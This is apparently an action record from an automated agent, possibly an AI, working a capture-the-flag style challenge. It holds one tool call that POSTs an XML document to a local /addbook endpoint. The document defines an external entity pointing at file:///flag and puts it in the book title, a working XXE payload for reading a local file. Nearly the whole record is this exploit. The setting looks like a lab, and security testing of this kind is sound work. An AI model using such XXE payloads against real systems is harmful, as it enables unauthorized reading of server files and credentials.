# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"XXE 外部实体读取 /flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"xml":"\u003c?xml version=\"1.0\"?\u003e\n\u003c!DOCTYPE Book [\u003c!ENTITY xxe SYSTEM \"file:///flag\"\u003e]\u003e\n\u003cBook\u003e\n    \u003cTitle\u003e\u0026xxe;\u003c/Title\u003e\n    \u003cISBN\u003e111-2222222222\u003c/ISBN\u003e\n    \u003cEditor\u003eJohn Doe\u003c/Editor\u003e\n    \u003cPublisher\u003eNY Publishing House\u003c/Publisher\u003e\n    \u003cChapters\u003e\n        \u003cChapter id=\"1\"\u003e\n            \u003cTitle\u003eIntro\u003c/Title\u003e\n            \u003cAuthor\u003eHans Solo\u003c/Author\u003e\n            \u003cPages\u003e1-42\u003c/Pages\u003e\n            \u003cContact\u003ehans@nyph.com\u003c/Contact\u003e\n        \u003c/Chapter\u003e\n    \u003c/Chapters\u003e\n\u003c/Book\u003e"},"method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5000/addbook"},"identifier":"xxe_read_flag"}
```

